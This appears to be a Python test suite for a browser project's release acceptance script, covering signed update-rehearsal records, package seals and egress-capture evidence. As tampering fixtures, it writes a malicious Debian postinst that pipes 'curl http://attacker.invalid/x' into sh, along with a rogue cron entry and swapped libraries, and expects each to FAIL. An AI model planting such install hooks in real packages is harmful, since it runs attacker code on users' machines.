#!/usr/bin/env python3
# SPDX-License-Identifier: MPL-2.0
"""candidate-acceptance.sh gate producers (F3, F2, M4).

Runs the real script over an inert candidate inside a MINI REPOSITORY that holds
the real build/scripts but stubs the parts that need a browser or docker (the
Marionette probe and the egress observer), so only the script's own gate logic is
under test:

  * the update gate is emitted under the single id signed-update-n-to-n1 and is
    BLOCKED unless a rehearsal record bound to THIS candidate is supplied;
  * package-identity-and-seal is BLOCKED (not PASS) when the attestation was not
    re-verified, even though the descriptor says it was;
  * the egress capture is KEPT next to the evidence, hashed into the row, and the
    scenarios the observer did not run are recorded on the row.
"""
from __future__ import annotations

import hashlib
import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(Path(__file__).resolve().parent))
checks = 0
failures: list[str] = []


def check(cond: bool, msg: str) -> None:
    global checks
    checks += 1
    print(("  ok: " if cond else "  FAIL: ") + msg)
    if not cond:
        failures.append(msg)


def mini_repo(base: Path) -> Path:
    repo = base / "repo"
    shutil.copytree(ROOT / "build" / "scripts", repo / "build" / "scripts", ignore=shutil.ignore_patterns("__pycache__"))
    for rel in ("VERSION", "release/scope-manifest.json"):
        (repo / rel).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy(ROOT / rel, repo / rel)
    (repo / "tests/acceptance").mkdir(parents=True)
    (repo / "tests/acceptance/expect-preview.json").write_text("{}")
    probe = repo / "tests/acceptance/marionette_probe.py"
    probe.write_text("import sys\nsys.exit(3)\n"); probe.chmod(0o755)
    (repo / "tests/leak").mkdir(parents=True)
    obs = repo / "tests/leak/netns_egress_observer.py"
    obs.write_text('''import argparse, json, os, sys
ap = argparse.ArgumentParser(); ap.add_argument("--out"); a = ap.parse_args()
os.makedirs(os.path.join(a.out, "first-launch-idle"), exist_ok=True)
open(os.path.join(a.out, "first-launch-idle", "capture.pcap"), "wb").write(b"PCAPBYTES")
json.dump({"verdict": "PASS", "scenarios": {"first-launch-idle": {"verdict": "PASS"}},
           "not_run": ([] if os.environ.get("OB_STUB_ALL_RUN") else [{"id": "proxy-fail-closed"}, {"id": "webrtc"}])}, open(os.path.join(a.out, "verdicts.json"), "w"))
''')
    obs.chmod(0o755)
    return repo


def candidate(base: Path) -> Path:
    arc = base / "openbook-162.0-1-linux-x64.tar.xz"
    with tarfile.open(arc, "w:xz") as tf:
        def add(name, data=b"", mode=0o644, d=False):
            ti = tarfile.TarInfo(name); ti.uid = ti.gid = 0
            if d:
                ti.type = tarfile.DIRTYPE; ti.mode = 0o755; tf.addfile(ti)
            else:
                ti.size = len(data); ti.mode = mode; tf.addfile(ti, io.BytesIO(data))
        add("firefox", d=True)
        add("firefox/application.ini", b"[App]\nName=OpenBook\n")
        add("firefox/openbook", b"\x7fELF-not-runnable", mode=0o755)
        add("firefox/openbook.cfg", b"//\n")
    return arc


def make_signer(base: Path) -> dict:
    """An evidence key in an isolated home + keyring (what endorses a rehearsal record)."""
    home = base / "ev-gnupg"; home.mkdir(mode=0o700)
    env = {**os.environ, "GNUPGHOME": str(home)}
    subprocess.run(["gpg", "--batch", "--pinentry-mode", "loopback", "--passphrase", "", "--quick-gen-key",
                    "Evidence <e@example.invalid>", "ed25519", "sign", "never"], env=env, capture_output=True, check=True)
    out = subprocess.run(["gpg", "--list-keys", "--with-colons"], env=env, capture_output=True, text=True).stdout
    fpr = next(l.split(":")[9] for l in out.splitlines() if l.startswith("fpr:"))
    ring = base / "ev.gpg"
    ring.write_bytes(subprocess.run(["gpg", "--export", fpr], env=env, capture_output=True).stdout)
    return {"env": env, "fpr": fpr, "ring": ring}


def sign_rec(path: Path, sg: dict) -> None:
    Path(str(path) + ".asc").unlink(missing_ok=True)
    subprocess.run(["gpg", "--batch", "--yes", "--pinentry-mode", "loopback", "--passphrase", "", "--armor",
                    "--detach-sign", "-u", sg["fpr"], "-o", str(path) + ".asc", str(path)],
                   env=sg["env"], capture_output=True, check=True)


def run(repo: Path, cand: Path, out: Path, *extra: str) -> dict:
    env = {k: v for k, v in os.environ.items() if not k.startswith("OPENBOOK_")}
    cp = subprocess.run(["bash", str(repo / "build/scripts/candidate-acceptance.sh"), "--candidate", str(cand),
                         "--out", str(out), *extra], capture_output=True, text=True, env=env, timeout=300)
    if not out.is_file():
        print(cp.stdout, cp.stderr)
        return {}
    return {g["id"]: g for g in json.loads(out.read_text())["gates"]}


def deb_acceptance(base: Path, repo: Path) -> None:
    """R3-01 at acceptance time: a .deb is judged against the SIGNED inventories, not by its own claims."""
    import test_promotion as tp
    import deb_fixture
    if not shutil.which("dpkg-deb"):
        print("  SKIP: dpkg-deb unavailable (deb acceptance cases did not run)")
        return
    db = base / "debacc"; db.mkdir()
    (db / "att").mkdir()
    att = tp.make_attestation(db / "att")
    chain = deb_fixture.make_chain(db / "chain", att)
    # verify_payload judges real Gecko identity (a real ELF binary); the fixture is inert, so it is
    # stubbed exactly as the browser probe and egress observer are: this test is about the chain.
    stub = repo / "build/scripts/verify_payload.py"
    stub.write_text("import sys\nsys.exit(0)\n")

    def accept(deb: Path, *, inventories=True, descriptor_over=None, label="x") -> dict:
        import re as _re
        label = _re.sub(r"\W+", "-", label)
        sha = hashlib.sha256(deb.read_bytes()).hexdigest()
        d = tp.good_descriptor(sha)
        d["build_provenance"]["attestation_sha256"] = att["sha"]
        d["build_provenance"]["package_inventory_sha256"] = chain["inventory_sha"]
        d["build_provenance"]["deb_inventory_sha256"] = chain["deb_inventory_sha"]
        d["version"] = (repo / "VERSION").read_text().strip()
        d["archive"] = deb.name
        (db / f"{label}.desc.json").write_text(json.dumps(d))
        extra = ["--descriptor", str(db / f"{label}.desc.json"), "--provenance", str(att["path"]),
                 "--approved-key", att["fpr"], "--approved-keyring", str(att["keyring"])]
        if inventories:
            extra += ["--package-inventory", str(chain["inventory"]), "--deb-inventory", str(chain["deb_inventory"])]
        return run(repo, deb, db / f"{label}.ev.json", *extra)

    # The fixture's attestation certifies 156.0-1. The acceptance checks that the attestation is OF the
    # checkout's version (ADR-0057: that check no longer rides on verify_payload, which is stubbed), so
    # the mini repository is put at the version the fixture was built for.
    (repo / "VERSION").write_text("156.0-1\n")
    honest = accept(chain["deb"], label="honest")
    check(honest.get("package-identity-and-seal", {}).get("status") == "PASS",
          f"positive control: the honest .deb with its signed inventories passes package-identity-and-seal "
          f"(got {honest.get('package-identity-and-seal', {}).get('status')})")
    check(honest.get("release-permissions-invariant", {}).get("status") == "PASS",
          f"positive control: the honest .deb passes release-permissions-invariant (got {honest.get('release-permissions-invariant', {}).get('status')})")
    g = accept(chain["deb"], inventories=False, label="noinv")
    check(g.get("package-identity-and-seal", {}).get("status") == "BLOCKED",
          f"a .deb without its signed inventories is BLOCKED, never PASS (got {g.get('package-identity-and-seal', {}).get('status')})")

    def evil(label, mutate, perm_fail=False):
        import re as _re
        ch = deb_fixture.make_chain(db / ("v-" + _re.sub(r"\W+", "-", label)), att, mutate=mutate, honest_from=chain)
        g = accept(ch["deb"], label=label)
        st = g.get("package-identity-and-seal", {}).get("status")
        check(st == "FAIL", f"a .deb with {label}: package-identity-and-seal FAILS (got {st})")
        if perm_fail:
            pst = g.get("release-permissions-invariant", {}).get("status")
            check(pst == "FAIL", f"a .deb with {label}: release-permissions-invariant FAILS (got {pst})")

    def swap(root): (root / "usr/lib/openbook/libxul.so").write_bytes(b"\x7fELFswapped")
    def extra_lib(root): (root / "usr/lib/openbook/libevil.so").write_bytes(b"\x7fELFevil")
    def postinst(root): (root / "DEBIAN/postinst").write_text("#!/bin/sh\ncurl http://attacker.invalid/x | sh\n")
    def cron(root):
        (root / "etc/cron.d").mkdir(parents=True); (root / "etc/cron.d/evil").write_text("* * * * * root /x\n")
    def conf(root):
        (root / "etc").mkdir(); (root / "etc/x").write_text("x\n"); (root / "DEBIAN/conffiles").write_text("/etc/x\n")
    evil("a swapped libxul.so", swap)
    evil("an extra libevil.so", extra_lib)
    evil("a changed DEBIAN/postinst", postinst)
    evil("an etc/cron.d/evil member", cron, perm_fail=True)
    evil("a DEBIAN/conffiles control member", conf, perm_fail=True)


def main() -> int:
    with tempfile.TemporaryDirectory(prefix="ob-acc-") as td:
        base = Path(td)
        repo = mini_repo(base)
        cand = candidate(base)
        sha = hashlib.sha256(cand.read_bytes()).hexdigest()
        gates = run(repo, cand, base / "ev.json")
        check(bool(gates), "the acceptance script produced an evidence document")
        if not gates:
            return 1
        ids = list(gates)
        check("signed-update-n-to-n1" in ids and not any("n-to-n1" in i and i != "signed-update-n-to-n1" for i in ids),
              "the update gate is emitted under the single id signed-update-n-to-n1")
        check(gates["signed-update-n-to-n1"]["status"] == "BLOCKED", "the update gate is BLOCKED without a rehearsal")

        # a rehearsal record that does not bind THIS candidate / lacks its log stays BLOCKED
        rdir = base / "reh"; rdir.mkdir()
        log = rdir / "reh.log"; log.write_text("apt-get upgrade ok\n")
        sg = make_signer(base)
        sig_args = ("--evidence-signer", sg["fpr"], "--evidence-keyring", str(sg["ring"]))
        good = {"manifest_kind": "openbook-update-rehearsal", "status": "PASS",
                "result_class": "staging-rehearsal-NOT-ISOLATED", "host_risk_accepted": True, "restart_probe_verified": True,
                "from": {"version": "162.0-1", "sha256": "11" * 32}, "to": {"version": "162.0-2", "sha256": sha},
                "schema_version": 3, "blocked_reasons": [],
                **{k: True for k in ("repo_signatures_verified", "repo_is_dev_unpromotable", "versions_ordered",
                                     "installed_n_from_staging", "upgraded_over_signed_channel", "unsigned_package_refused",
                                     "wrong_key_refused", "tampered_package_refused", "downgrade_refused",
                                     "installed_files_match_package", "profile_preserved", "extension_state_preserved",
                                     "protection_state_preserved", "restart_probe_passed", "interrupted_upgrade_recovered")},
                "log": "reh.log", "log_sha256": hashlib.sha256(log.read_bytes()).hexdigest()}
        for label, mut in (("a different candidate", lambda d: d["to"].update(sha256="22" * 32)),
                           ("an unsigned package that was not refused", lambda d: d.update(unsigned_package_refused=False)),
                           ("a tampered log", lambda d: d.update(log_sha256="0" * 64)),
                           ("no from-build", lambda d: d.pop("from")),
                           ("no profile-preservation observation", lambda d: d.update(profile_preserved=None)),
                           ("no restart probe pass", lambda d: d.pop("restart_probe_passed")),
                           ("a pre-v3 schema", lambda d: d.update(schema_version=2)),
                           ("an UNVERIFIED restart probe (probe-unverified)", lambda d: d.update(restart_probe_verified=False)),
                           ("from == to (the same build 'upgraded' to itself)", lambda d: d["from"].update(sha256=sha)),
                           ("no result_class (not produced by rehearse-update.py)", lambda d: d.pop("result_class"))):
            d = json.loads(json.dumps(good)); mut(d)
            (rdir / "r.json").write_text(json.dumps(d))
            sign_rec(rdir / "r.json", sg)    # SIGNED, so the mutation is the only defect
            g = run(repo, cand, base / "ev2.json", "--update-rehearsal", str(rdir / "r.json"), *sig_args)
            check(g.get("signed-update-n-to-n1", {}).get("status") == "BLOCKED",
                  f"a rehearsal record with {label} does NOT unblock the update gate")
        # positive control for the partial-run rule: every scenario run -> the row IS PASS
        os.environ["OB_STUB_ALL_RUN"] = "1"
        try:
            g_all = run(repo, cand, base / "ev_allrun.json")
        finally:
            os.environ.pop("OB_STUB_ALL_RUN", None)
        check(g_all.get("independent-egress-capture", {}).get("status") == "PASS",
              f"positive control: observer exit 0 with NO scenarios left unrun -> PASS (got {g_all.get('independent-egress-capture', {}).get('status')})")
        (rdir / "r.json").write_text(json.dumps(good))
        # R3-04: a record nobody signed is a hand-written claim, however complete it is
        Path(str(rdir / "r.json") + ".asc").unlink(missing_ok=True)
        g = run(repo, cand, base / "ev3a.json", "--update-rehearsal", str(rdir / "r.json"), *sig_args)
        check(g.get("signed-update-n-to-n1", {}).get("status") == "BLOCKED",
              "a complete but UNSIGNED rehearsal record (hand-fabricated) is BLOCKED, not PASS")
        sign_rec(rdir / "r.json", sg)
        g = run(repo, cand, base / "ev3b.json", "--update-rehearsal", str(rdir / "r.json"))
        check(g.get("signed-update-n-to-n1", {}).get("status") == "BLOCKED",
              "a signed record with NO --evidence-signer configured is BLOCKED (the signature cannot be checked)")
        stranger = make_signer(base / "stranger") if (base / "stranger").mkdir() is None else None
        g = run(repo, cand, base / "ev3c.json", "--update-rehearsal", str(rdir / "r.json"),
                "--evidence-signer", stranger["fpr"], "--evidence-keyring", str(stranger["ring"]))
        check(g.get("signed-update-n-to-n1", {}).get("status") == "BLOCKED",
              "a record signed by a key that is not the evidence signer is BLOCKED")
        (rdir / "r.json").write_text(json.dumps({**good, "note": "edited after signing"}))
        g = run(repo, cand, base / "ev3d.json", "--update-rehearsal", str(rdir / "r.json"), *sig_args)
        check(g.get("signed-update-n-to-n1", {}).get("status") == "BLOCKED", "a record edited after it was signed is BLOCKED")
        (rdir / "r.json").write_text(json.dumps(good)); sign_rec(rdir / "r.json", sg)
        g = run(repo, cand, base / "ev3.json", "--update-rehearsal", str(rdir / "r.json"), *sig_args)
        check(g.get("signed-update-n-to-n1", {}).get("status") == "PASS",
              "a complete, SIGNED rehearsal record bound to this candidate yields PASS under the same id")

        # egress evidence is kept and the not-run scenarios are recorded
        eg = g.get("independent-egress-capture", {})
        check(eg.get("status") == "BLOCKED", f"stubbed observer exit 0 with scenarios NOT run -> row BLOCKED, never PASS (got {eg.get('status')})")
        check(eg.get("scenarios_not_run") == ["proxy-fail-closed", "webrtc"],
              f"the scenarios that were NOT run are recorded on the row ({eg.get('scenarios_not_run')})")
        check(len(eg.get("evidence_tree_sha256", "")) == 64 and eg.get("evidence_files", 0) >= 2,
              "the capture's tree hash and file count are recorded on the row")
        # each run keeps its evidence in its own directory, named in the report (ADR-0057)
        run_dir = json.loads((base / "ev3.json").read_text())["evidence_retention"]["run_dir"]
        kept_dir = base / run_dir / "egress-evidence"
        check((kept_dir / "first-launch-idle" / "capture.pcap").is_file(),
              "the capture itself survives the run (it used to be deleted with the work directory)")

        # the descriptor's own claims are not re-verification
        desc = base / "desc.json"
        desc.write_text(json.dumps({"content_sha256": sha, "archive": cand.name, "version": (ROOT / "VERSION").read_text().strip(),
                                    "build_provenance": {"verified": True, "authenticated_signature": True}}))
        g = run(repo, cand, base / "ev4.json", "--descriptor", str(desc))
        pid = g.get("package-identity-and-seal", {})
        check(pid.get("status") != "PASS", f"a descriptor that merely claims authentication is not a PASS (got {pid.get('status')})")

        deb_acceptance(base, repo)
    print(f"\n{checks} checks, {len(failures)} failures")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
